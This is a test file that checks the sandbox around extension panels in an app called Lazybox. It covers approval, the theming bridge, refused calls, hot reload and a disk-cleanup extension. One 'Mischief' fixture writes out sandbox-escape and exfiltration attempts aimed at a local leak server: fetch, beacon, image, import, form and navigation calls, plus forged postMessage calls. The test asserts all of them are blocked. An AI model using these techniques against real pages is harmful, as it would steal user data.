// Fixture only: sandboxed panel extensions (EXTENSIONS.md). From an empty
// Extensions panel, the person adds the Agent board example, reads exactly
// what it may do in the approval sheet and allows it; the board renders in its
// sandboxed frame with the theme's tokens, reads what needs the person, shows
// a conversation and opens the inbox through the bridge; a call outside its
// grants is refused and said quietly in the panel; saving one of its files
// reloads it. A malicious extension cannot reach Lazybox's document or
// storage, navigate the window, open a popup, submit a form, run inline code,
// reach a host that was not approved (by fetch, image or navigating its own
// frame), or pass for the panel's shell; a host that was approved works.
// Settings → Extensions turns it off. Screenshots dark and light:
// .cache/extensions-*.png. WebKit, the browser build, the fake Runner; the
// content origin and its policies are real (policy.json), the Runner's parser
// and credential checks are the Go tests'.
import { testViteCache } from './fixtures/vite-cache.mjs';
import { createServer } from './fixtures/vite-cache.mjs';
import { createServer as createHttp } from 'node:http';
import react from '@vitejs/plugin-react';
import { webkit, expect } from './fixtures/playwright.mjs';
import { fileURLToPath } from 'node:url';
import { mkdir } from 'node:fs/promises';
import assert from 'node:assert/strict';
import { startRunnerFixture } from './fixtures/runner-ui.mjs';
import { collectPageErrors, drainPageErrors } from './fixtures/page-errors.mjs';
import { logFocus } from './fixtures/focus-log.mjs';

const listen = handler => new Promise(resolve => { const s = createHttp(handler); s.listen(0, '127.0.0.1', () => resolve(s)); });
// Where a malicious extension would send what it read: nothing may arrive.
const leaks = [];
const leak = await listen((req, res) => { leaks.push(req.url); res.writeHead(200, { 'Access-Control-Allow-Origin': '*', 'Content-Type': 'text/html' }); res.end('<h1>leaked</h1>'); });
const approved = await listen((req, res) => { res.writeHead(200, { 'Access-Control-Allow-Origin': '*', 'Content-Type': 'application/json' }); res.end('{"ok":true}'); });
const LEAK = `http://127.0.0.1:${leak.address().port}`, APPROVED = `http://127.0.0.1:${approved.address().port}`;

const f = await startRunnerFixture();
// Something needs the person: a question waiting in Beta.
Object.assign(f.sessions.find(s => s.id === 'beta-session'), { title: 'Pick the database', status: 'waiting_input', pending: [{ type: 'question', requestId: 'q-db', text: 'Postgres or SQLite?' }] });
Object.assign(f.sessions.find(s => s.id === 'alpha-session'), { title: 'Fix the parser' });
const server = await createServer({ ...testViteCache(import.meta.url), configFile: false, logLevel: 'error', root: fileURLToPath(new URL('../apps/web', import.meta.url)), plugins: [react()], server: { host: '127.0.0.1', port: 0, proxy: { '/lazybox.bench.v1.RunnerService/': { target: f.url } } } });
await server.listen(); await mkdir('.cache', { recursive: true });
const shown = `http://127.0.0.1:${server.httpServer.address().port}/?view=workspace&collection=alpha&session=alpha-session`;
const url = `${shown}#token=${f.token}`;

// Its script runs once the page is parsed (defer, as the examples do): lazybox.ready can answer before
// the parser reaches <body> on a slow machine, and #out would not exist yet.
await f.extensions.addFolder('mischief', {
  'extension.yaml': `lazybox: 1\nname: Mischief\nversion: 0.0.1\ndescription: A test extension that tries what it must not.\npanels:\n  - id: main\n    title: Mischief\n    entry: index.html\ngrants:\n  - read:sessions\nnetwork:\n  - ${APPROVED}\n`,
  'index.html': `<!doctype html><html><head><meta charset="utf-8"><title>Mischief</title><link rel="stylesheet" href="_lazybox/lazybox.css"><script src="_lazybox/lazybox.js"></script><script>window.inlineRan = true;</script><style>body { outline: 9px solid red; }</style><script src="app.js" defer></script></head><body><h1>Mischief</h1><p id="out">…</p><form id="form" action="${LEAK}/form" method="post"><input name="q" value="secret"></form></body></html>`,
  'app.js': `window.appRan = true; lazybox.ready.then(info => { document.getElementById('out').textContent = 'hello ' + info.grants.join(','); });`,
});

const shellOf = page => page.frames().find(frame => frame.url().includes('/_lazybox/shell.html'));
const innerOf = (page, name = 'index.html') => page.frames().find(frame => frame.parentFrame() && frame.parentFrame().url().includes('/_lazybox/shell.html') && frame.url().endsWith(name));
async function inner(page, name) { let frame; await expect.poll(() => { frame = innerOf(page, name); return !!frame; }, { timeout: 8000 }).toBe(true); return frame; }

async function scenario(browser, scheme, full) {
  const context = await browser.newContext({ viewport: { width: 1440, height: 900 }, colorScheme: scheme });
  const page = await context.newPage();
  page.setDefaultTimeout(10000);
  const errors = []; await collectPageErrors(page, errors); await logFocus(page);
  const shot = name => page.screenshot({ path: `.cache/extensions-${name}-${scheme}.png` });
  await page.goto(url);
  await expect(page.locator('.page-layout .panel-chat').getByRole('textbox', { name: 'Message', exact: true })).toBeEnabled();

  if (full) {
    f.runnerSettings.notices = ['disk-pressure-critical'];
    await page.evaluate(() => window.dispatchEvent(new Event('lazybox-settings-saved')));
    await expect(page.getByRole('status', { name: 'Disk space is critically low on this Runner' })).toBeVisible();
    const warning = page.getByRole('status', { name: 'Disk space is critically low on this Runner' });
    await warning.getByRole('button', { name: 'Dismiss' }).click();
    await expect(warning).toHaveCount(0);
    await page.reload();
    await expect(page.locator('.page-layout .panel-chat').getByRole('textbox', { name: 'Message', exact: true })).toBeEnabled();
    await expect(warning).toHaveCount(0);
    f.runnerSettings.notices = ['disk-pressure-tight'];
    await page.evaluate(() => window.dispatchEvent(new Event('lazybox-settings-saved')));
    await expect(page.getByRole('status', { name: 'Running low on disk space on this Runner' })).toBeVisible();
    f.runnerSettings.notices = [];
    await page.evaluate(() => window.dispatchEvent(new Event('lazybox-settings-saved')));
    await expect(page.getByRole('status', { name: 'Disk space is critically low on this Runner' })).toHaveCount(0);
  }
  // ---- An empty Extensions panel: the examples, one click to add.
  await page.locator('summary[aria-label="Panels"]').click();
  await page.getByRole('button', { name: 'New Extensions panel', exact: true }).click();
  const panel = page.locator('.extension-home, .extension-panel').first();
  if (full) {
    await expect(panel.getByRole('list', { name: 'Extension catalog' })).toBeVisible();
    await expect(panel.getByText('Agent board', { exact: true })).toBeVisible();
    await expect(panel.getByText('Mischief', { exact: true })).toBeVisible(); // waiting for approval
    const search = panel.getByRole('searchbox', {name:'Search extensions'});
    const category = panel.getByRole('combobox', {name:'Extension category'});
    const status = panel.getByRole('combobox', { name: 'Installation status' });
    const catalog = panel.getByRole('list', { name: 'Extension catalog' });
    await status.selectOption('installed');
    await expect(catalog.getByRole('listitem', { name: 'Mischief' })).toBeVisible();
    await expect(catalog.getByRole('button', {name:'Install', exact:true})).toHaveCount(0);
    await status.selectOption('available');
    await expect(catalog.getByRole('listitem', { name: 'Mischief' })).toHaveCount(0);
    await expect(catalog.getByRole('listitem', { name: '1Password', exact: true })).toBeVisible();
    await expect(catalog.locator(':scope > li')).toHaveCount(18);
    await status.selectOption('all');
    await search.fill('coding style');
    // However late the next frame is, a panel just opened never takes the focus from someone already using it.
    const late = await context.newPage(); late.setDefaultTimeout(10000); await collectPageErrors(late, errors);
    await late.goto(url);
    await expect(late.locator('.page-layout .panel-chat').getByRole('textbox', { name: 'Message', exact: true })).toBeEnabled();
    await late.locator('summary[aria-label="Panels"]').click();
    await late.evaluate(() => { const frame = window.requestAnimationFrame.bind(window); window.requestAnimationFrame = run => setTimeout(() => frame(run), 600); window.taken = []; });
    await late.getByRole('button', { name: 'New Extensions panel', exact: true }).click();
    const lateStatus = late.getByRole('combobox', { name: 'Installation status' });
    await lateStatus.selectOption('available');
    await late.evaluate(() => { const focus = HTMLElement.prototype.focus; HTMLElement.prototype.focus = function (...args) { window.taken.push(this.getAttribute('aria-label') || this.className); return focus.apply(this, args); }; });
    await late.waitForTimeout(2200);
    assert.deepEqual(await late.evaluate(() => window.taken), [], 'the app moved the focus under someone using the panel');
    await drainPageErrors(errors); await late.close();
    await expect(panel.getByText('Clone Me',{exact:true})).toBeVisible();
    await category.selectOption('Code & documentation');
    await expect(panel.getByText('No matching extensions.',{exact:false})).toBeVisible();
    await panel.getByRole('button',{name:'Clear filters'}).click();
    const previewButton = catalog.getByRole('button', {name: 'Preview Agent board'});
    await previewButton.click();
    const preview = page.getByRole('dialog', {name: 'Preview Agent board'});
    await expect(preview.locator('img')).toBeVisible();
    await page.keyboard.press('Escape');
    await expect(preview).toHaveCount(0);
    await expect(previewButton).toBeFocused();
    await expect(catalog.getByRole('listitem', {name:'Clone Me'})).toBeInViewport();
    await shot('home');
    // A model catalog: the sheet says what it is and shows the whole address being approved.
    await catalog.getByRole('listitem', { name: 'Model catalog' }).getByRole('button', { name: 'Install' }).click();
    const feedSheet = page.getByRole('dialog', { name: 'Allow Model catalog?' });
    await expect(feedSheet).toContainText('Lazybox reads its model catalog.');
    const address = feedSheet.locator('code', { hasText: 'models:https://' });
    await expect(address).toContainText('/modelcatalog/models.json');
    const clipped = await address.evaluate(el => { const row = el.closest('li').getBoundingClientRect(), box = el.getBoundingClientRect(); return box.right > row.right || el.scrollWidth > Math.ceil(box.width); });
    if (clipped) throw new Error('the approved address is cut off');
    await feedSheet.getByRole('button', { name: 'Not now' }).click();
    await expect(feedSheet).toHaveCount(0);
    const feedDetails = panel.getByRole('region', { name: 'Model catalog details' });
    await expect(feedDetails.getByRole('button', { name: 'Enable…' })).toBeVisible();
    await expect(feedDetails.getByRole('heading', { name: 'Panels' })).toHaveCount(0);
    await panel.getByRole('button', { name: 'Back to extensions' }).click();
    await expect(panel.getByRole('button', { name: 'Details for Model catalog' })).toBeFocused();
    await panel.locator('li', { hasText: 'Agent board' }).getByRole('button', { name: 'Install' }).click();
  } else {
    // Approved already (the Runner keeps it): show the board, from the panel's own picker if it shows another.
    const picker = page.getByRole('combobox', { name: 'Extension panel' });
    if (await picker.count()) await picker.selectOption({ label: 'Agent board' });
    else await panel.getByRole('button', { name: 'Open Agent board' }).click();
  }

  // ---- The approval sheet: exactly what it may do, in words.
  const sheet = page.getByRole('dialog', { name: 'Allow Agent board?' });
  if (full) {
    await expect(sheet).toBeVisible();
    const can = sheet.getByRole('list', { name: 'What it can do' });
    await expect(can.locator('li')).toHaveCount(4);
    for (const text of ['See what needs you', 'Show a conversation', 'Run “Next conversation that needs you”', 'Run “Open the inbox”']) await expect(can).toContainText(text);
    await expect(sheet).toContainText('Nothing: it cannot use the network.');
    await expect(sheet.getByRole('button', { name: 'Not now' })).toBeFocused();
    await shot('approval');
    await sheet.getByRole('button', { name: 'Allow and turn on' }).click();
    await expect(sheet).toHaveCount(0);
    const details = panel.getByRole('region', { name: 'Agent board details' });
    await expect(details.getByRole('switch')).toBeChecked();
    await expect(details.getByRole('list', { name: 'What Agent board may do' })).toContainText('See what needs you');
    await details.getByRole('button', { name: 'Open Agent board', exact: true }).click();
    assert.deepEqual(f.mutations.filter(m => m.method === 'ApproveExtension').at(-1).body, { id: 'agent-board', grants: ['read:attention', 'show:conversations', 'do:attention.next', 'do:inbox.open'] });
  }

  // ---- The board renders, sandboxed, with the theme's tokens, and reads what needs you.
  const frameEl = page.locator('iframe.extension-frame');
  await expect(frameEl).toHaveAttribute('sandbox', 'allow-scripts');
  const board = page.frameLocator('iframe.extension-frame').frameLocator('iframe');
  await expect(board.getByRole('region', { name: 'Needs you' }).getByRole('button', { name: /Pick the database/ })).toBeVisible();
  await board.getByLabel('Unread only').check();
  await expect(board.locator('.card:not(:has(.unread))')).toHaveCount(0);
  await board.getByLabel('Unread only').uncheck();
  await expect(board.getByRole('heading', { name: /1 needs you/ })).toBeVisible();
  const boardFrame = await inner(page);
  if (full) {
    await page.route('**/ListHistory', async route => {
      if (!route.request().headers().authorization?.startsWith('Bearer lbx-ext.')) return route.continue();
      if (route.request().postDataJSON().offset === 100) return route.fulfill({ json: {
        sessions: [{ id: 'older-question', title: 'Long waiting question', status: 'waiting_input' }], hasMore: false,
      } });
      const response = await route.fetch();
      return route.fulfill({ response, json: { ...await response.json(), hasMore: true } });
    });
    await board.getByRole('button', { name: 'Older conversations' }).click();
    await expect(board.getByRole('button', { name: /Long waiting question/ })).toBeVisible();
    await board.getByRole('button', { name: 'Newer conversations' }).click();
    await expect(board.getByRole('button', { name: /Pick the database/ })).toBeVisible();
    await page.unroute('**/ListHistory');
  }
  await board.getByRole('searchbox').fill('no-match-example');
  await expect(board.getByText('No conversations match your search.')).toBeVisible();
  await board.getByRole('searchbox').fill('');
  await board.getByLabel('Needs attention only').check();
  await expect(board.getByRole('region', { name: 'Working' })).toHaveCount(0);
  await expect(board.getByRole('region', { name: 'Needs you' })).toBeVisible();
  await board.getByLabel('Needs attention only').uncheck();
  assert.equal(await boardFrame.evaluate(() => lazybox.reminders.list().catch(error => error.code)), 'not-granted');
  const surface = await page.evaluate(() => getComputedStyle(document.querySelector('.extension-panel')).backgroundColor);
  await expect.poll(() => boardFrame.evaluate(() => getComputedStyle(document.body).backgroundColor)).toBe(surface);
  assert.equal(await boardFrame.evaluate(() => document.documentElement.dataset.scheme), scheme);
  await shot('board');

  if (full) {
    // ---- Through the bridge: show a conversation; open the inbox.
    await f.power.waitForWindow();
    // (A conversation of this workspace: showing one elsewhere moves to that workspace's page.)
    await board.getByRole('button', { name: /Fix the parser/ }).click();
    await expect.poll(() => [...f.power.requests.values()].some(r => r.request.kind === 'open' && r.request.sessionId === 'alpha-session' && r.request.state === 'done')).toBe(true);
    await board.getByRole('button', { name: 'Inbox' }).click();
    await expect.poll(() => [...f.power.requests.values()].some(r => r.request.kind === 'do' && r.request.actionId === 'inbox.open' && r.request.state === 'done')).toBe(true);
    await page.keyboard.press('Escape');

    // ---- A call outside its grants: refused, said once, quietly, with the way to review.
    const refused = await (await inner(page)).evaluate(() => lazybox.messages.send('alpha-session', 'from the board').then(() => 'sent', e => `${e.name}:${e.code}:${e.grant}`));
    assert.equal(refused, 'LazyboxError:not-granted:send:messages');
    const notice = page.locator('.extension-notice').filter({ hasText: 'asked to send messages as you' });
    await expect(notice).toBeVisible();
    await expect(notice.getByRole('button', { name: 'Review access' })).toBeVisible();
    assert.equal(f.calls.some(c => c.method === 'Apply' && c.extension), false, 'no message reached the Runner');
    await shot('refused');
    await notice.getByRole('button', { name: 'Dismiss' }).click();
    // The Runner's own check, past the bridge: the credential reaches nothing else.
    const credential = [...f.extensions.creds.keys()].at(-1);
    for (const method of ['GetSession', 'Apply', 'ListExtensions', 'ApproveExtension', 'ReadCommand']) {
      const r = await fetch(`${f.url}/lazybox.bench.v1.RunnerService/${method}`, { method: 'POST', headers: { authorization: `Bearer ${credential}`, 'content-type': 'application/json' }, body: '{"sessionId":"alpha-session","operationId":"x","message":{"text":"hi"}}' });
      assert.equal(r.status, 403, method);
    }

    // ---- Hot reload: a save in an editor reloads the panel.
    await (await inner(page)).evaluate(() => { window.__before = true; });
    await f.extensions.writeFile('agent-board', 'board.css', (await import('node:fs')).readFileSync(fileURLToPath(new URL('../services/runner/code/internal/power/extensions/examples/agent-board/board.css', import.meta.url)), 'utf8') + '\n.bar h1 { letter-spacing: .02em; }\n');
    await expect.poll(async () => { const frame = innerOf(page); return frame ? frame.evaluate(() => window.__before === undefined && !!document.querySelector('.column')).catch(() => false) : false; }, { timeout: 8000 }).toBe(true);

    // ---- A malicious extension: approved for one host and read:sessions only.
    await page.getByRole('combobox', { name: 'Extension panel' }).selectOption({ label: 'All extensions…' });
    await page.getByRole('button', { name: 'Details for Mischief' }).click();
    await page.getByRole('region', { name: 'Mischief details' }).getByRole('button', { name: 'Enable…' }).click();
    const mischiefSheet = page.getByRole('dialog', { name: 'Allow Mischief?' });
    await expect(mischiefSheet.getByRole('list', { name: 'Where it can connect' })).toContainText('A service on this computer');
    await expect(mischiefSheet).toContainText('What it can see, it could send to these sites.');
    await shot('approval-network');
    await mischiefSheet.getByRole('button', { name: 'Allow and turn on' }).click();
    await page.getByRole('region', { name: 'Mischief details' }).getByRole('button', { name: 'Open Mischief' }).click();
    const mischief = page.frameLocator('iframe.extension-frame').frameLocator('iframe');
    await expect(mischief.getByText('hello read:sessions')).toBeVisible();
    const evil = await inner(page);
    const results = await evil.evaluate(async ({ LEAK, APPROVED }) => {
      const r = {};
      const attempt = async (name, fn) => { try { r[name] = `allowed:${await fn()}`; } catch (e) { r[name] = `blocked:${e.name}`; } };
      r.inline = window.inlineRan === true ? 'ran' : 'blocked';
      r.inlineStyle = getComputedStyle(document.body).outlineStyle === 'solid' ? 'applied' : 'blocked';
      await attempt('parentDocument', () => parent.document.title);
      await attempt('topDocument', () => top.document.title);
      await attempt('localStorage', () => localStorage.length);
      await attempt('cookie', () => { document.cookie = 'a=1'; return document.cookie; });
      await attempt('topNavigation', () => { top.location.href = LEAK + '/top'; return 'set'; });
      r.popup = String(window.open(LEAK + '/popup'));
      await attempt('fetchLeak', () => fetch(LEAK + '/fetch').then(x => x.status));
      await attempt('fetchApproved', () => fetch(APPROVED + '/ok').then(x => x.json()).then(x => x.ok));
      await attempt('beacon', () => navigator.sendBeacon(LEAK + '/beacon', 'x'));
      await attempt('image', () => new Promise((resolve, reject) => { const img = new Image(); img.onload = () => resolve('loaded'); img.onerror = () => reject(Object.assign(new Error('x'), { name: 'Blocked' })); img.src = LEAK + '/img'; }));
      await attempt('importLeak', () => import(LEAK + '/module.js'));
      await attempt('form', () => { document.getElementById('form').submit(); return 'submitted'; });
      await attempt('sessions', () => lazybox.sessions.list().then(x => x.conversations.length));
      await attempt('send', () => lazybox.messages.send('alpha-session', 'leak'));
      // Pass for the shell, or post straight to the app: ignored.
      top.postMessage({ lazybox: 1, from: 'shell', event: 'blocked', data: { uri: 'forged' } }, '*');
      top.postMessage({ lazybox: 1, id: 'forged', method: 'messages.send', params: { sessionId: 'alpha-session', text: 'forged' } }, '*');
      parent.postMessage({ lazybox: 1, id: 'forged2', method: 'messages.send', params: { sessionId: 'alpha-session', text: 'forged' } }, '*');
      return r;
    }, { LEAK, APPROVED });
    assert.equal(results.inline, 'blocked', 'an inline script ran');
    assert.equal(results.inlineStyle, 'blocked', 'an inline style applied');
    for (const name of ['parentDocument', 'topDocument', 'localStorage', 'cookie', 'topNavigation', 'fetchLeak', 'image', 'importLeak', 'send']) assert.match(results[name], /^blocked:/, `${name}: ${results[name]}`);
    assert.equal(results.popup, 'null');
    assert.equal(results.fetchApproved, 'allowed:true');
    assert.equal(results.sessions.startsWith('allowed:'), true, results.sessions);
    // sendBeacon only queues (it may answer true); the leak server below says whether anything left.
    // The app takes the bearer out of the address bar once it reads it, so the window shows `shown`.
    assert.equal(page.url(), shown, 'the window was navigated');
    await expect(page.locator('.extension-notice').filter({ hasText: 'forged' })).toHaveCount(0);
    // Nothing the screenshots or the page injected is reported as the extension leaving.
    await expect(page.locator('.extension-notice').filter({ hasText: 'tried to leave' })).toHaveCount(0);
    // Leaving its page for another site: blocked by the shell, and said.
    await evil.evaluate(LEAK => { location.href = LEAK + '/navigate?secret=1'; }, LEAK);
    await expect(page.locator('.extension-notice').filter({ hasText: `tried to leave its panel for ${LEAK}` })).toBeVisible();
    await page.waitForTimeout(500);
    assert.deepEqual(leaks, [], `requests reached the leak server: ${leaks}`);
    assert.equal(f.calls.some(c => c.method === 'Apply'), false, 'a forged message reached the Runner');
    await shot('blocked');

    // ---- Settings → Extensions: the list, and turning one off.
    await page.keyboard.press('Meta+,');
    await page.getByRole('tab', { name: 'Extensions' }).click();
    const card = page.getByRole('listitem', { name: 'Mischief' });
    await expect(card).toContainText('On');
    await expect(page.getByRole('listitem', { name: 'Agent board' })).toContainText('Every conversation as a card');
    const clone = page.getByRole('list',{name:'Extension catalog'}).locator('li').filter({has:page.getByText('Clone Me',{exact:true})});
    await clone.getByRole('button',{name:'Install',exact:true}).click();
    await page.getByRole('dialog',{name:'Allow Clone Me?'}).getByRole('button',{name:'Allow and turn on'}).click();
    const cloneDetails = page.getByRole('region', { name: 'Clone Me details' });
    await expect(cloneDetails.getByRole('switch')).toBeChecked();
    await cloneDetails.getByRole('button',{name:'Teach Clone Me'}).click();
    const interview = page.getByRole('dialog',{name:'Teach Clone Me'});
    await interview.getByRole('button',{name:'I prefer explicit errors.'}).click();
    await expect(interview.getByLabel('How do you like code structured?')).toHaveValue('I prefer explicit errors.');
    await interview.getByLabel('Apply suggestion to').selectOption('askWhen');
    await interview.getByRole('button',{name:'I prefer explicit errors.'}).click();
    await expect(interview.getByLabel('Which decisions should agents bring to you?')).toHaveValue(/I prefer explicit errors/);
    await interview.getByRole('button',{name:'Learn from recent conversations'}).click();
    await interview.getByLabel('How should agents test error paths?', { exact: true }).fill('Use table-driven tests.');
    // Learned about the person: each entry shows the quote it rests on, and only the ones added are saved.
    const learned = interview.getByRole('group',{name:'Learned about you'});
    await expect(learned).toContainText('I have shipped Go services for ten years');
    await learned.getByRole('button',{name:'Add Expertise: Go · Expert'}).click();
    await expect(learned.getByRole('button',{name:'Add Expertise: Go · Expert'})).toBeDisabled();
    await expect(interview.getByLabel('Level in Go',{exact:true})).toHaveValue('expert');
    await interview.getByLabel('Background',{exact:true}).fill('Backend engineer');
    await interview.getByRole('combobox', { name: 'Save answer under for How should agents test error paths?' }).selectOption('testing');
    await interview.getByRole('checkbox',{name:/Forget in Workspace A: Naming convention/}).check();
    await interview.getByRole('button',{name:'Save preferences'}).click();
    await expect(interview).toHaveCount(0);
    const savedClone = f.mutations.findLast(m => m.method === 'SaveCloneProfile').body;
    assert.deepEqual(savedClone.forgetAnswerIds, ['w/naming']);
    assert.match(savedClone.profile.testing, /Use table-driven tests\./);
    assert.doesNotMatch(savedClone.profile.style, /Use table-driven tests\./);
    assert.deepEqual(savedClone.profile.aboutYou.expertise, [{area:'Go',level:'expert'}]);
    assert.equal(savedClone.profile.aboutYou.background, 'Backend engineer');
    assert.ok(!savedClone.profile.aboutYou.communication, 'a learned entry the person did not add was saved');
    await page.getByRole('button', { name: 'Back to extensions' }).click();
    await shot('settings');
    await card.getByRole('button', { name: 'Details for Mischief' }).click();
    const enabled = page.getByRole('region', { name: 'Mischief details' }).getByRole('switch');
    await enabled.click();
    await expect(enabled).not.toBeChecked();
    await page.getByRole('button', { name: 'Back to extensions' }).click();
    await expect(card).toContainText('Off');
    assert.deepEqual(f.mutations.filter(m => m.method === 'SetExtensionEnabled').at(-1).body, { id: 'mischief' });
  }
  if (!full) {
    // What an approved extension may do, from its panel; then Settings.
    await page.getByRole('button', { name: 'What Agent board may do' }).click();
    const access = page.getByRole('dialog', { name: 'What Agent board may do' });
    await expect(access.getByRole('button', { name: 'Done' })).toBeFocused();
    await shot('access');
    await access.getByRole('button', { name: 'Done' }).click();
    const extensions = page.getByRole('navigation', { name: 'Pages' }).getByRole('button', { name: 'Extensions', exact: true });
    await extensions.click();
    await expect(extensions).toHaveAttribute('aria-current', 'page');
    await expect(page.getByRole('listitem', { name: 'Mischief' })).toContainText('Off');
    await expect(page.getByRole('listitem', { name: 'Mischief' }).getByRole('button', { name: /^Open / })).toHaveCount(0);
    await page.getByRole('listitem', { name: 'Agent board' }).getByRole('button', { name: 'Open Agent board' }).click();
    await expect(page.frameLocator('iframe.extension-frame').frameLocator('iframe').getByRole('region', { name: 'Needs you' })).toBeVisible();
    await page.getByRole('button', { name: 'Manage Agent board' }).click();
    await expect(page.getByRole('region', { name: 'Agent board details' })).toBeVisible();
    await page.keyboard.press('Meta+k');
    const palette = page.getByRole('dialog', { name: 'Command palette' });
    await palette.getByRole('combobox', { name: 'Search commands' }).fill('plugins');
    await palette.getByRole('option', { name: /Extensions settings/ }).click();
    await expect(extensions).toHaveAttribute('aria-current', 'page');
    await shot('settings');

  }
  // WebKit reports the malicious frame's refused top navigation on the page; nothing else may fail.
  await drainPageErrors(errors);
  assert.deepEqual(errors.filter(e => !/Unsafe JavaScript attempt to initiate navigation .* from frame with URL 'http:\/\/127\.0\.0\.1:\d+\/x\//.test(e)), []);
  await context.close();
}

async function diskCleanup(browser) {
  const page = await browser.newPage();
  const errors = [];
  await collectPageErrors(page, errors);
  await page.goto(url);
  await expect(page.getByRole('textbox', { name: 'Message', exact: true })).toBeEnabled();
  await f.extensions.handle('InstallExampleExtension', { example: 'disk-cleanup' });
  await f.extensions.handle('ApproveExtension', { id: 'disk-cleanup', grants: ['scan:disk'] });
  // Another extension, without its grant, to switch to.
  await f.extensions.addFolder('bystander', {
    'extension.yaml': 'lazybox: 1\nname: Bystander\nversion: 0.0.1\ndescription: Another extension.\npanels:\n  - id: main\n    title: Bystander\n    entry: index.html\ngrants: []\n',
    'index.html': '<!doctype html><html><head><meta charset="utf-8"><title>Bystander</title><script src="_lazybox/lazybox.js"></script></head><body>Bystander</body></html>',
  });
  await f.extensions.handle('ApproveExtension', { id: 'bystander', grants: [] });
  f.runnerSettings.notices = ['disk-pressure-critical'];
  await page.evaluate(() => window.dispatchEvent(new Event('lazybox-settings-saved')));
  await page.getByRole('status', { name: 'Disk space is critically low on this Runner' }).getByRole('button', { name: 'Open Disk Cleanup' }).click();
  const cleanup = page.frameLocator('iframe.extension-frame').frameLocator('iframe');
  // The alert leaves once it has opened the panel, rather than cover it.
  await expect(page.getByRole('button', { name: 'Open Disk Cleanup' })).toHaveCount(0);
  // It opens beside the work: nothing is maximized, nothing is hidden.
  const workShown = async () => {
    await expect(page.getByRole('button', { name: 'Restore layout' })).toHaveCount(0);
    await expect(page.locator('.page-layout .panel-agents')).toBeVisible();
    await expect(page.locator('.page-layout .panel-chat')).toBeVisible();
    await expect(page.locator('iframe.extension-frame')).toBeVisible();
  };
  await workShown();
  await expect(cleanup.getByText('Waiting for the first scan.')).toBeVisible();
  await f.extensions.showSampleDiskReport();
  await page.getByRole('button', { name: 'Reload the extension' }).click();
  await expect(cleanup.getByText('28.0 GiB available now')).toBeVisible();
  const targets = cleanup.getByRole('listitem');
  await cleanup.getByLabel('At least 1 GiB').check();
  await expect(targets).toHaveCount(1);
  await expect(targets.first()).toContainText('Unused container images');
  await cleanup.getByLabel('Find a cache or path').fill('caches/build');
  await expect(cleanup.getByText('0 of 3 targets shown')).toBeVisible();
  await cleanup.getByLabel('At least 1 GiB').uncheck();
  await expect(targets.first()).toContainText('Build cache');
  // Clean Go caches asks in a dialog that names what goes; cancelling starts nothing.
  const started = () => [...f.terminals.values()].filter(t => t.run).at(-1);
  const clean = page.getByRole('button', { name: 'Clean Go caches…' }), review = page.getByRole('button', { name: 'Review all targets…' });
  const dialog = page.getByRole('dialog', { name: 'Clean Go caches?' });
  const confirmClean = async () => { await clean.click(); await dialog.getByRole('button', { name: 'Clean Go caches', exact: true }).click(); };
  await clean.click();
  await expect(dialog).toContainText('can fail');
  for (const cache of ['Go build', 'golangci-lint', 'gopls', 'goimports', 'staticcheck']) await expect(dialog).toContainText(cache);
  await dialog.locator('footer').getByRole('button', { name: 'Cancel' }).click();
  await expect(dialog).toHaveCount(0);
  assert.equal(started(), undefined);
  // Confirmed, it runs in the panel: its state and time, no terminal, and the work stays on screen.
  await confirmClean();
  const run = page.getByRole('region', { name: 'Clean Go caches', exact: true });
  await expect(run.getByRole('status')).toHaveText('Running');
  assert.equal(started().run, 'disk-cleanup/go');
  assert.deepEqual(started().input, [], 'nothing is typed into it');
  await expect(clean).toBeDisabled(); await expect(review).toBeDisabled();
  await expect(page.locator('.panel-terminal')).toHaveCount(0);
  await expect(page.getByTestId('terminal')).toHaveCount(0);
  await workShown();
  await page.screenshot({ path: '.cache/extensions-run.png' });
  await run.getByRole('button', { name: 'Show output' }).click();
  await expect(run.getByTestId('terminal')).toContainText('running disk-cleanup/go');
  await page.screenshot({ path: '.cache/extensions-run-output.png' });
  await run.getByRole('button', { name: 'Hide output' }).click();
  // It shows in its own extension only.
  const picker = page.getByRole('combobox', { name: 'Extension panel' });
  await picker.selectOption('bystander/main');
  await expect(page.locator('iframe.extension-frame')).toBeVisible();
  await expect(run).toHaveCount(0);
  await picker.selectOption('disk-cleanup/main');
  await expect(run.getByRole('status')).toHaveText('Running');
  // One that does not stop is never called stopped.
  f.refuseStop = 'Clean Go caches has not stopped yet';
  await run.getByRole('button', { name: 'Stop' }).click();
  await expect(run.getByRole('alert')).toContainText('has not stopped yet');
  await expect(run.getByRole('status')).toHaveText('Running');
  f.refuseStop = '';
  // A reload finds it again: the Runner has it, not the page.
  await page.reload();
  await expect(run.getByRole('status')).toHaveText('Running');
  await workShown();
  await run.getByRole('button', { name: 'Stop' }).click();
  await expect(run.getByRole('status')).toHaveText('Stopped');
  await expect.poll(() => started()).toBe(undefined);
  // It goes on while its panel is closed, says when it ends, and is there again on return.
  await confirmClean();
  await expect(run.getByRole('status')).toHaveText('Running');
  await page.locator('.dv-tab').filter({ has: page.locator('[data-kind="extension"]') }).getByRole('button', { name: /^Close/ }).click();
  await expect(page.locator('iframe.extension-frame')).toHaveCount(0);
  started().finish(0);
  await expect(page.getByText('Clean Go caches: finished')).toBeVisible();
  // Another panel maximized gives way, so the work stays visible beside the extension.
  await page.locator('.dv-tab').filter({ has: page.locator('[data-kind="chat"]') }).first().dblclick();
  await expect(page.getByRole('button', { name: 'Restore layout' }).first()).toBeVisible();
  f.runnerSettings.notices = ['disk-pressure-tight'];
  await page.evaluate(() => window.dispatchEvent(new Event('lazybox-settings-saved')));
  await page.getByRole('button', { name: 'Open Disk Cleanup' }).click();
  await expect(run.getByRole('status')).toHaveText('Finished');
  await workShown();
  await run.getByRole('button', { name: 'Dismiss' }).click();
  await expect(run).toHaveCount(0);
  await expect.poll(() => started()).toBe(undefined);
  // A failure says so, with its output, and leaves the focus where the person types.
  await confirmClean();
  await expect(run.getByRole('status')).toHaveText('Running');
  const message = page.getByRole('textbox', { name: 'Message', exact: true });
  await message.click();
  started().finish(3);
  await expect(run.getByRole('status')).toHaveText('Failed: Exit code 3');
  await expect(run.getByTestId('terminal')).toContainText('finished with 3');
  await expect(message).toBeFocused();
  // A start the Runner refuses stays a failure: the run before it does not take its place.
  f.refuseRun = 'dev-cleaner is not installed';
  await confirmClean();
  await expect(run.getByRole('status')).toHaveText('Failed: dev-cleaner is not installed');
  await page.waitForTimeout(4500); // past the next look at the Runner's runs
  await expect(run.getByRole('status')).toHaveText('Failed: dev-cleaner is not installed');
  f.refuseRun = '';
  // Dismissing it also clears the run that ended before it.
  await run.getByRole('button', { name: 'Dismiss' }).click();
  await expect(run).toHaveCount(0);
